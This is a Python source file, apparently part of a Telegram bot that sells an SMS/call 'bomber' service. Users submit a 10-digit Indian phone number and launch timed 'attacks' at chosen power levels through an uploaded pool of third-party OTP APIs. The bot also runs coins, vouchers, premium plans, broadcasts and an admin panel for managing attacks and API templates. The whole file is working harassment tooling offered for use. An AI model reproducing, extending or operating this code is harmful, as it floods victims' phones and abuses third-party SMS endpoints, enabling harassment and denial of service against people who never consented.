        bomber.user_states[user_id] = {"step": "admin_price_edit", "key": key}
        await query.edit_message_text(
            f"✏️ Send the new price for <b>{key}</b>:",
            reply_markup=back, parse_mode="HTML")

    elif data == "adm_maint":
        cur = maintenance_on()
        rows = [
            [InlineKeyboardButton("🔴 Turn ON (block users)", callback_data="maint_on")],
            [InlineKeyboardButton("🟢 Turn OFF (notify users)", callback_data="maint_off")],
            [InlineKeyboardButton("✏️ Edit message", callback_data="maint_edit")],
            [InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")],
        ]
        await query.edit_message_text(
            f"🔧 <b>MAINTENANCE MODE</b>\nCurrent: <b>{'🔴 ON' if cur else '🟢 OFF'}</b>",
            reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")

    elif data == "maint_on":
        bomber.db.set_setting("maintenance_mode", "on")
        await query.edit_message_text("🔴 <b>Maintenance ON</b> — non-admins blocked.", reply_markup=back, parse_mode="HTML")

    elif data == "maint_off":
        bomber.db.set_setting("maintenance_mode", "off")
        await query.edit_message_text("🟢 <b>Maintenance OFF</b> — broadcasting…", reply_markup=back, parse_mode="HTML")
        asyncio.create_task(_broadcast_back_online(context))

    elif data == "maint_edit":
        bomber.user_states[user_id] = {"step": "admin_maint_msg"}
        await query.edit_message_text(
            "✏️ Send the new maintenance message (HTML supported):",
            reply_markup=back, parse_mode="HTML")

    # ---- Two-option download menu ------------------------------------
    elif data == "adm_download_db":
        rows = [
            [InlineKeyboardButton("📊 Main DB (users, settings, etc.)", callback_data="adm_dl_main_db")],
            [InlineKeyboardButton("🔌 API DB (apis_data.json)", callback_data="adm_dl_api_db")],
            [InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")],
        ]
        await query.edit_message_text(
            "📄 <b>SELECT DATABASE TO DOWNLOAD</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "• <b>Main DB</b>: users, premium, settings, coins, vouchers, channels, logs\n"
            "• <b>API DB</b>: API pool configuration (apis_data.json)\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "Both are delivered as a well-formatted <b>.txt</b> file.",
            reply_markup=InlineKeyboardMarkup(rows),
            parse_mode="HTML",
        )

    elif data == "adm_dl_main_db":
        await query.edit_message_text("📄 Generating main DB snapshot…")
        try:
            await _send_main_db_txt(user_id, context)
            await query.edit_message_text(
                "✅ <b>Main DB snapshot sent above.</b>",
                reply_markup=back, parse_mode="HTML")
        except Exception as e:
            await query.edit_message_text(f"❌ Failed to send main DB: {e}")

    elif data == "adm_dl_api_db":
        await query.edit_message_text("📄 Generating API DB snapshot…")
        try:
            await _send_api_db_txt(user_id, context)
            await query.edit_message_text(
                "✅ <b>API DB snapshot sent above.</b>",
                reply_markup=back, parse_mode="HTML")
        except Exception as e:
            await query.edit_message_text(f"❌ Failed to send API DB: {e}")

    elif data == "adm_backup_now":
        ok, details = hosting.backup_now("chore(db): manual backup from admin panel", force=True)
        api_ok = await _sync_api_file_to_github()
        prefix = "✅" if ok else "❌"
        api_line = "✅ API JSON synced" if api_ok else "⚠️ API JSON not synced"
        await query.edit_message_text(
            f"{prefix} <b>GitHub Backup</b>\n{details}\n{api_line}", reply_markup=back, parse_mode="HTML")

    elif data == "adm_dbinfo":
        local_kb = round(os.path.getsize(DB_NAME) / 1024, 2) if os.path.exists(DB_NAME) else 0
        api_kb = round(os.path.getsize(API_DATA_FILE) / 1024, 2) if os.path.exists(API_DATA_FILE) else 0
        last_ok = hosting._state["last_ok"].strftime("%Y-%m-%d %H:%M:%S UTC") if hosting._state["last_ok"] else "never"
        text = (
            "🗄 <b>DB / SYNC INFO</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            f"Enabled: {'✅' if hosting.is_active() else '❌'}\n"
            f"Repo: <code>{hosting.GH_REPO or 'none'}</code> ({hosting.GH_BRANCH})\n"
            f"Main DB Path: <code>{hosting._resolve_gh_path()}</code>\n"
            f"API DB Path: <code>{_get_api_gh_path()}</code>\n"
            f"Local Main: {local_kb} KB\n"
            f"Local API: {api_kb} KB\n"
            f"Pushes: {hosting._state['pushes']}\n"
            f"Last: {last_ok}\n"
            f"Status: {hosting._state['last_msg']}"
        )
        await query.edit_message_text(text, reply_markup=back, parse_mode="HTML")

    elif data == "adm_api_mgr":
        await _show_api_manager(query)

    elif data == "api_sync_now":
        await query.edit_message_text("☁️ Syncing APIs to GitHub…")
        ok = await _sync_api_file_to_github()
        if ok:
            await query.edit_message_text(
                "✅ <b>API JSON synced to GitHub.</b>",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ API Manager", callback_data="adm_api_mgr")]]),
                parse_mode="HTML")
        else:
            await query.edit_message_text(
                "❌ <b>Sync failed.</b>\nCheck GitHub credentials in hosting.py / env vars.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ API Manager", callback_data="adm_api_mgr")]]),
                parse_mode="HTML")

    elif data == "api_check_all":
        await query.edit_message_text("🔍 Testing all APIs (may consume 1 hit per API)…")
        results = await bomber.check_apis_working()
        ok = sum(1 for r in results if r["ok"])
        fail = len(results) - ok
        await query.edit_message_text(
            f"🔍 <b>API CHECK COMPLETE</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"✅ Working: <b>{ok}</b>\n❌ Failed/Disabled: <b>{fail}</b>\n"
            f"Total: <b>{len(results)}</b>",
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ API Manager", callback_data="adm_api_mgr")]]),
            parse_mode="HTML")

    elif data.startswith("api_del_"):
        api_id = int(data.split("api_del_", 1)[1])
        api_db.delete(api_id)
        bomber.load_apis()
        await _show_api_manager(query, edit=True)

    elif data == "api_upload_help":
        await query.edit_message_text(
            "📤 <b>UPLOAD APIS VIA TXT</b>\n"
            "━━━━━━━━━━━━━━━━━━━━\n"
            "Send a .txt file. Each line is a JSON object:\n\n"
            '<code>{"name":"API1","url":"https://api.com/send?phone={no}","method":"GET"}</code>\n'
            '<code>{"name":"API2","url":"https://api.com/send","method":"POST","body":{"phone":"{no}"}}</code>\n\n'
            "Placeholders: <code>{no}</code>, <code>{cc}</code>, <code>{mobile}</code>\n"
            "APIs are stored in <code>apis_data.json</code> (separate file, synced to your DB repo).",
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ API Manager", callback_data="adm_api_mgr")]]),
            parse_mode="HTML")

    elif data.startswith("adm_stop_attack_"):
        target_uid = int(data.split("adm_stop_attack_", 1)[1])
        if target_uid in bomber.active_attacks:
            await bomber.stop_bombing(target_uid)
            await query.edit_message_text(
                f"🛑 Stopped attack for <code>{target_uid}</code>.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Active Attacks", callback_data="adm_attacks")]]),
                parse_mode="HTML")
        else:
            await query.answer("Already stopped.", show_alert=True)

    elif data.startswith("adm_revoke_vip_"):
        target_uid = int(data.split("adm_revoke_vip_", 1)[1])
        bomber.db.revoke_premium(target_uid)
        await query.answer(f"Revoked VIP from {target_uid}", show_alert=True)
        await _show_premium_list(query)

    elif data.startswith("adm_power_edit_"):
        target_uid = int(data.split("adm_power_edit_", 1)[1])
        bomber.user_states[user_id] = {"step": "admin_edit_powers", "target": target_uid}
        await query.edit_message_text(
            f"⚡ Send allowed power modes for <code>{target_uid}</code>.\n"
            "Comma-separated, e.g. <code>100,200</code> or <code>100,200,300</code>\n"
            "Available: 100, 200, 300",
            reply_markup=back, parse_mode="HTML")

    elif data.startswith("adm_unban_"):
        target_uid = int(data.split("adm_unban_", 1)[1])
        bomber.db.set_ban_status(target_uid, False)
        await query.answer(f"Unbanned {target_uid}", show_alert=True)
        await _show_banned_list(query)


# ==========================================
# 📋 ADMIN SUB-PANELS
# ==========================================
async def _show_active_attacks(query):
    if not bomber.active_attacks:
        await query.edit_message_text(
            "🔥 <b>ACTIVE ATTACKS</b>\n\n✅ No attacks currently running.",
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]]),
            parse_mode="HTML")
        return

    lines = [f"🔥 <b>ACTIVE ATTACKS ({len(bomber.active_attacks)})</b>", "━━━━━━━━━━━━━━━━━━━━"]
    rows = []
    now = time.time()
    for uid, atk in list(bomber.active_attacks.items()):
        elapsed = int(now - atk["start_time"])
        remaining = max(0, int(atk["expires_at"] - now))
        if remaining == 0:
            remaining = 0

        def fmt(s):
            h = s // 3600
            m = (s % 3600) // 60
            s2 = s % 60
            if h:
                return f"{h}h {m}m {s2}s"
            if m:
                return f"{m}m {s2}s"
            return f"{s2}s"

        uname = f"@{atk['username']}" if atk.get("username") else (atk.get("first_name") or "unknown")
        lines.append("")
        lines.append(f"🎯 <b>+91 {atk['phone']}</b>")
        lines.append(f"👤 {uname} (<code>{uid}</code>)")
        lines.append(f"⏱ Started: <b>{fmt(elapsed)}</b> ago")
        lines.append(f"⌛ Remaining: <b>{fmt(remaining)}</b> / {atk['duration']}m")
        lines.append(f"⚡ Power: <b>{atk['power']}%</b> | ✅{atk['success']} ❌{atk['failed']}")
        rows.append([InlineKeyboardButton(f"🛑 Stop {atk['phone']}", callback_data=f"adm_stop_attack_{uid}")])
    rows.append([InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")])

    text = "\n".join(lines)
    if len(text) > 3900:
        text = text[:3850] + "\n…<i>truncated</i>"
    await query.edit_message_text(text, reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")


async def _show_premium_list(query):
    users = bomber.db.get_premium_users()
    if not users:
        await query.edit_message_text(
            "💎 <b>PREMIUM USERS</b>\n\nNo active premium users.",
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]]),
            parse_mode="HTML")
        return
    lines = [f"💎 <b>PREMIUM USERS ({len(users)})</b>", "━━━━━━━━━━━━━━━━━━━━"]
    rows = []
    for u in users[:20]:
        uname = f"@{u['username']}" if u["username"] else "—"
        exp = u["premium_expiry"] or ""
        try:
            exp_str = datetime.fromisoformat(exp).strftime("%m-%d %H:%M")
        except Exception:
            exp_str = str(exp)[:16]
        lines.append(f"• <code>{u['user_id']}</code> {uname} — exp: {exp_str}")
        rows.append([
            InlineKeyboardButton(f"⚡ Powers ({u['user_id']})", callback_data=f"adm_power_edit_{u['user_id']}"),
            InlineKeyboardButton("🗑 Revoke", callback_data=f"adm_revoke_vip_{u['user_id']}"),
        ])
    if len(users) > 20:
        lines.append(f"<i>…and {len(users) - 20} more</i>")
    rows.append([InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")])
    await query.edit_message_text("\n".join(lines), reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")


async def _show_banned_list(query):
    users = bomber.db.get_banned_users()
    if not users:
        await query.edit_message_text(
            "🚫 <b>BANNED USERS</b>\n\nNo banned users.",
            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]]),
            parse_mode="HTML")
        return
    lines = [f"🚫 <b>BANNED USERS ({len(users)})</b>", "━━━━━━━━━━━━━━━━━━━━"]
    rows = []
    for u in users[:20]:
        uname = f"@{u['username']}" if u["username"] else (u["first_name"] or "—")
        lines.append(f"• <code>{u['user_id']}</code> {uname}")
        rows.append([InlineKeyboardButton(f"✅ Unban {u['user_id']}", callback_data=f"adm_unban_{u['user_id']}")])
    rows.append([InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")])
    await query.edit_message_text("\n".join(lines), reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")


async def _show_api_manager(query, edit=False):
    apis = api_db.get_all()
    enabled = len(api_db.get_enabled())
    lines = [
        "🔌 <b>API MANAGER</b>",
        "━━━━━━━━━━━━━━━━━━━━",
        f"File: <code>{API_DATA_FILE}</code>",
        f"GitHub path: <code>{_get_api_gh_path()}</code>",
        f"Total: <b>{len(apis)}</b> | ✅ Enabled: <b>{enabled}</b>",
        "━━━━━━━━━━━━━━━━━━━━",
    ]
    if not apis:
        lines.append("No APIs configured. Upload a .txt file to add some.")
    else:
        for a in apis[:15]:
            st = "✅" if a.get("enabled", True) else "❌"
            lat = f" | {a['last_latency']}ms" if a.get("last_latency") else ""
            lines.append(
                f"{st} <b>{a.get('name', 'API')}</b> — "
                f"{a.get('method', 'GET')} {a.get('url', '')[:40]}{lat}"
            )
        if len(apis) > 15:
            lines.append(f"<i>…and {len(apis) - 15} more</i>")

    rows = [
        [InlineKeyboardButton("🔍 Check All APIs", callback_data="api_check_all")],
        [InlineKeyboardButton("📤 Upload via TXT", callback_data="api_upload_help")],
        [InlineKeyboardButton("☁️ Sync APIs to GitHub", callback_data="api_sync_now")],
    ]
    for a in apis[:8]:
        rows.append([InlineKeyboardButton(
            f"🗑 Delete {a.get('name', 'API')}", callback_data=f"api_del_{a.get('id')}")])
    rows.append([InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")])

    text = "\n".join(lines)
    if len(text) > 4000:
        text = text[:3900] + "\n…<i>truncated</i>"
    await query.edit_message_text(text, reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")


# ==========================================
# 💬 TEXT MESSAGE HANDLER
# ==========================================
async def handle_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.message or not update.message.text:
        return
    user = update.effective_user
    user_id = user.id
    text = update.message.text.strip()

    bomber.db.add_user(user_id, user.username, user.first_name)
    if not await ensure_user_allowed(update, context):
        return

    if text == "🚀 Launch Attack":
        await show_attack_menu(update, context); return
    if text == "🛑 Stop Attack":
        await stop_command(update, context); return
    if text == "💎 Premium Plans":
        await show_premium_menu(update, context); return
    if text == "💼 Wallet & Coins":
        await show_wallet_menu(update, context); return
    if text == "👤 Account & Referrals":
        await show_account_info(update, context); return
    if text == "🏓 Ping":
        await ping_cmd(update, context); return
    if text == "🛠 Admin Panel" and bomber.is_admin(user_id):
        await open_admin_panel(update, context); return

    state = bomber.user_states.get(user_id)
    if not state:
        return
    step = state.get("step")

    if step == "awaiting_custom_duration":
        if not text.isdigit():
            await update.message.reply_text(f"❌ Enter a number 1–{PREMIUM_DURATION}.")
            return
        mins = int(text)
        if mins < 1 or mins > PREMIUM_DURATION:
            await update.message.reply_text(f"❌ Must be 1–{PREMIUM_DURATION} minutes.")
            return
        bomber.user_states[user_id] = {"step": "awaiting_power", "duration": mins}
        await show_power_menu(update, context, mins)
        return

    if step == "awaiting_phone":
        if not text.isdigit() or len(text) != 10:
            await update.message.reply_text("❌ Send a valid <b>10-digit</b> Indian mobile number.", parse_mode="HTML")
            return
        duration = state.get("duration", NORMAL_DURATION)
        power = state.get("power", "100")
        bomber.user_states.pop(user_id, None)
        result_msg = await bomber.start_bombing(
            user_id, text, duration, power,
            username=user.username, first_name=user.first_name,
        )
        await update.message.reply_text(result_msg, parse_mode="HTML")
        return

    if step == "awaiting_voucher_code":
        bomber.user_states.pop(user_id, None)
        code = text.strip().upper()
        result = bomber.db.redeem_voucher(code, user_id)
        if "error" in result:
            msgs = {"not_found": "❌ Voucher not found.", "expired": "❌ Voucher expired.",
                    "used_up": "❌ Voucher used up.", "already_redeemed": "❌ Already redeemed."}
            await update.message.reply_text(msgs.get(result["error"], "❌ Invalid voucher."))
            return
        new_bal = bomber.db.get_coins(user_id)
        await update.message.reply_text(
            f"✅ <b>Voucher Redeemed!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"🎟 Code: <code>{code}</code>\n"
            f"🪙 Added: <b>+{result['coins']} coins</b>\n"
            f"💰 New Balance: <b>{new_bal} coins</b>",
            parse_mode="HTML")
        return

    if bomber.is_admin(user_id):
        if step == "admin_toggle_protect":
            if not text.isdigit() or len(text) != 10:
                await update.message.reply_text("❌ Send a 10-digit number.")
                return
            bomber.user_states.pop(user_id, None)
            if bomber.db.is_number_protected(text):
                bomber.db.unprotect_number(text, user_id)
                await update.message.reply_text(f"🔓 Unprotected <code>+91 {text}</code>.", parse_mode="HTML")
            else:
                bomber.db.protect_number(text, user_id)
                await update.message.reply_text(f"🛡 Protected <code>+91 {text}</code>.", parse_mode="HTML")
            return

        if step == "admin_channel_action":
            parts = text.split()
            bomber.user_states.pop(user_id, None)
            if len(parts) >= 2 and parts[0].lower() == "add":
                ch = parts[1]
                link = parts[2] if len(parts) > 2 else ""
                title = ch
                try:
                    lookup = int(ch) if ch.lstrip("-").isdigit() else ch
                    chat_obj = await context.bot.get_chat(lookup)
                    title = chat_obj.title or ch
                    if not link and getattr(chat_obj, "username", None):
                        link = f"https://t.me/{chat_obj.username}"
                except Exception:
                    pass
                bomber.db.add_force_channel(ch, title=title, invite_link=link)
                await update.message.reply_text(f"📢 Added channel <code>{ch}</code>.", parse_mode="HTML")
                return
            if len(parts) == 2 and parts[0].lower() == "remove":
                bomber.db.remove_force_channel(parts[1])
                await update.message.reply_text(f"🗑 Removed channel <code>{parts[1]}</code>.", parse_mode="HTML")
                return
            await update.message.reply_text(
                "❌ Use <code>add &lt;chat_id|@username&gt; [link]</code> or <code>remove &lt;chat_id|@username&gt;</code>.",
                parse_mode="HTML")
            return

        if step == "admin_broadcast_text":
            bomber.user_states.pop(user_id, None)
            user_ids = bomber.db.get_all_user_ids()
            sent, failed = 0, 0
            status_msg = await update.message.reply_text(f"📣 Broadcasting to {len(user_ids)} users…")
            for uid in user_ids:
                try:
                    await context.bot.send_message(chat_id=uid, text=text, parse_mode="HTML")
                    sent += 1
                    await asyncio.sleep(0.05)
                except Exception:
                    failed += 1
            bomber.db.log_activity(user_id, "BROADCAST", f"sent={sent} failed={failed}")
            await status_msg.edit_text(
                f"✅ Broadcast: <b>{sent}</b> sent, <b>{failed}</b> failed.", parse_mode="HTML")
            return

        if step == "admin_gen_voucher":
            bomber.user_states.pop(user_id, None)
            parts = text.split()
            if len(parts) < 2 or not parts[0].isdigit() or not parts[1].isdigit():
                await update.message.reply_text(
                    "❌ Format: <code>coins uses [days]</code>", parse_mode="HTML")
                return
            coins = int(parts[0])
            uses = int(parts[1])
            days = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else None
            if coins < 1 or uses < 1:
                await update.message.reply_text("❌ Must be positive.")
                return
            expiry = (datetime.now() + timedelta(days=days)).isoformat() if days else None
            code = bomber.db.create_voucher(coins, uses, expiry, user_id)
            if not code:
                await update.message.reply_text("❌ Failed to generate.")
                return
            exp_str = f"{days} days" if days else "Never"
            await update.message.reply_text(
                f"✅ <b>Voucher Created!</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"🎟 <b>Code:</b> <code>{code}</code>\n"
                f"🪙 <b>Coins:</b> {coins}\n"
                f"🎯 <b>Uses:</b> {uses}\n"
                f"📅 <b>Expires:</b> {exp_str}",
                parse_mode="HTML")
            return

        if step == "admin_give_coins":
            bomber.user_states.pop(user_id, None)
            parts = text.split()
            if len(parts) != 2 or not parts[0].isdigit() or not parts[1].isdigit():
                await update.message.reply_text("❌ Format: <code>&lt;user_id&gt; &lt;amount&gt;</code>", parse_mode="HTML")
                return
            tid, amount = int(parts[0]), int(parts[1])
            if amount < 1:
                await update.message.reply_text("❌ Amount must be positive.")
                return
            new_bal = bomber.db.add_coins(tid, amount, "coin_add")
            await update.message.reply_text(
                f"🪙 Gave <b>{amount} coins</b> to <code>{tid}</code>.\nNew balance: <b>{new_bal}</b>",
                parse_mode="HTML")
            return

        if step == "admin_price_edit":
            key = state.get("key")
            bomber.user_states.pop(user_id, None)
            bomber.db.set_setting(f"price_{key}", text)
            await update.message.reply_text(
                f"✅ Price for <b>{key}</b> set to <b>{text}</b>.", parse_mode="HTML")
            return

        if step == "admin_maint_msg":
            bomber.user_states.pop(user_id, None)
            bomber.db.set_setting("maintenance_msg", text)
            await update.message.reply_text("✅ Maintenance message updated.", parse_mode="HTML")
            return

        if step == "admin_edit_powers":
            target = state.get("target")
            bomber.user_states.pop(user_id, None)
            powers = [p.strip() for p in text.split(",") if p.strip() in POWER_MODES]
            if not powers:
                await update.message.reply_text("❌ No valid modes (use: 100,200,300).")
                return
            bomber.db.set_user_powers(target, powers)
            await update.message.reply_text(
                f"⚡ Updated powers for <code>{target}</code>: <b>{', '.join(powers)}</b>",
                parse_mode="HTML")
            return


# ==========================================
# 📤 DOCUMENT HANDLER — API upload via TXT
# ==========================================
async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.message or not update.message.document:
        return
    user = update.effective_user
    if not bomber.is_admin(user.id):
        return
    doc = update.message.document
    if doc.file_size and doc.file_size > 2 * 1024 * 1024:
        await update.message.reply_text("❌ File too large (max 2 MB).")
        return

    msg = await update.message.reply_text("📥 Reading file…")
    try:
        file = await context.bot.get_file(doc.file_id)
        content = await file.download_as_bytearray()
        text = bytes(content).decode("utf-8", errors="ignore")
    except Exception as e:
        await msg.edit_text(f"❌ Download failed: {e}")
        return

    added = 0
    errors = 0
    for line in text.splitlines():
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        try:
            obj = json.loads(line)
            if not isinstance(obj, dict) or "url" not in obj:
                errors += 1
                continue
            api_db.add(
                name=obj.get("name"),
                url=obj["url"],
                method=obj.get("method", "GET"),
                headers=obj.get("headers"),
                body=obj.get("body"),
            )
            added += 1
        except Exception:
            errors += 1

    bomber.load_apis()
    await _sync_api_file_to_github()  # push immediately after bulk upload
    await msg.edit_text(
        f"📤 <b>API UPLOAD COMPLETE</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"✅ Added: <b>{added}</b>\n"
        f"❌ Errors: <b>{errors}</b>\n"
        f"🔌 Total active APIs: <b>{len(ALL_APIS)}</b>\n"
        f"💾 Saved to: <code>{API_DATA_FILE}</code>\n"
        f"☁️ Synced to GitHub: <b>attempted</b>",
        parse_mode="HTML")


# ==========================================
# 🏁 MAIN
# ==========================================
def main():
    loop = asyncio.new_event_loop()
    asyncio.set_event_loop(loop)

    # ---- Bootstrap: pull API JSON from GitHub, migrate if needed ----
    try:
        loop.run_until_complete(_pull_api_file_from_github())
    except Exception as e:
        logger.warning(f"Boot API pull failed: {e}")

    api_db.load()  # reload in case pull updated the file

    if not api_db.apis:
        migrated = bomber._migrate_apis_if_needed()
        if migrated:
            try:
                loop.run_until_complete(_sync_api_file_to_github())
            except Exception as e:
                logger.warning(f"Post-migration API push failed: {e}")

    bomber.load_apis()  # populate ALL_APIS from api_db

    app = Application.builder().token(BOT_TOKEN).build()

    # User commands
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("stop", stop_command))
    app.add_handler(CommandHandler("wallet", wallet_cmd))
    app.add_handler(CommandHandler("redeem", redeem_cmd))
    app.add_handler(CommandHandler("ping", ping_cmd))

    # Admin commands
    app.add_handler(CommandHandler("admin", open_admin_panel))
    app.add_handler(CommandHandler("backup", backup_cmd))
    app.add_handler(CommandHandler("dbinfo", dbinfo_cmd))
    app.add_handler(CommandHandler("downloaddb", download_db_cmd))
    app.add_handler(CommandHandler("protect", protect_cmd))
    app.add_handler(CommandHandler("unprotect", unprotect_cmd))
    app.add_handler(CommandHandler("protected", protected_list_cmd))
    app.add_handler(CommandHandler("grant", grant_vip_cmd))
    app.add_handler(CommandHandler("revoke", revoke_vip_cmd))
    app.add_handler(CommandHandler("ban", ban_cmd))
    app.add_handler(CommandHandler("unban", unban_cmd))
    app.add_handler(CommandHandler("addchannel", add_channel_cmd))
    app.add_handler(CommandHandler("remchannel", remove_channel_cmd))
    app.add_handler(CommandHandler("logs", logs_cmd))
    app.add_handler(CommandHandler("genvoucher", gen_voucher_cmd))
    app.add_handler(CommandHandler("delvoucher", del_voucher_cmd))
    app.add_handler(CommandHandler("givecoins", give_coins_cmd))
    app.add_handler(CommandHandler("maint", maint_cmd))
    app.add_handler(CommandHandler("setprice", setprice_cmd))
    app.add_handler(CommandHandler("setpowers", setpowers_cmd))

    # Documents (API upload)
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))

    # Callbacks & text
    app.add_handler(CallbackQueryHandler(handle_callback))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))

    logger.info(f"Bot is running… (APIs: {len(ALL_APIS)}, Main DB: {DB_NAME}, API file: {API_DATA_FILE})")
    app.run_polling()


if __name__ == "__main__":
    main()